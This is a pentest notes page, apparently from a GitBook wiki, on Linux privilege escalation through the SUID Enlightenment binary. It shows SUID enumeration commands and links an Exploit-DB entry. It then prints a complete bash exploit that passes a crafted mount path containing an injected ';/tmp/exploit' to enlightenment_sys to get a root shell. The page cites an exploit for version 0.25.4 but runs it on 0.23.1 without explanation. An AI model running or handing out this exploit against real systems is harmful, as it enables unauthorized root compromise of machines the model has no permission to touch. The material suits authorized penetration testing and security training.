---
title: "SUID Enlightenment Abuse | Linux Privilege Escalation"
description: >-
  SUID (Enlightenment) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: id-card
layout:
  title:
    visible: true
---

# SUID Enlightenment

## What It Is

SUID binaries execute with the privileges of their owner, often root. A vulnerable, outdated, or overly flexible SUID binary can read protected files, spawn a privileged shell, or execute attacker-controlled code. This specific page focuses on **SUID (Enlightenment)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
find / -perm -4000 -type f 2>/dev/null
```

## Examples

We begin by searching for SUID files belonging to our user. To do this, execute the following command:

```bash
find / -perm -4000 2>/dev/null
```

By analyzing the output, we notice the presence of the binary **enlightenment**.

<figure><img src="../../.gitbook/assets/image (769).png" alt=""><figcaption></figcaption></figure>

We're exploring the vulnerabilities associated with this binary. After some research, we identify an applicable exploit for version **0.25.4**.

{% embed url="https://www.exploit-db.com/exploits/51180" %}

<figure><img src="../../.gitbook/assets/image (770).png" alt=""><figcaption></figcaption></figure>

However, by checking the current version of Enlightenment installed on the system, we find that this is the older version **0.23.1**.

<figure><img src="../../.gitbook/assets/image (771).png" alt=""><figcaption></figcaption></figure>

We test the following exploit to exploit vulnerability:

```bash
#!/usr/bin/bash

file="/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys"
mkdir -p /tmp/net
mkdir -p "/dev/../tmp/;/tmp/exploit"
echo "/bin/sh" > /tmp/exploit
chmod a+x /tmp/exploit
${file} /bin/mount -o noexec,nosuid,utf8,nodev,iocharset=utf8,utf8=0,utf8=1,uid=$(id -u), "/dev/../tmp/;/tmp/exploit" /tmp///net
rm -rf /tmp/exploit
rm -rf /tmp/net
```

```bash
./exploit.sh
```

After performing the exploit, we get a shell with root privileges.

<figure><img src="../../.gitbook/assets/image (772).png" alt=""><figcaption></figcaption></figure>
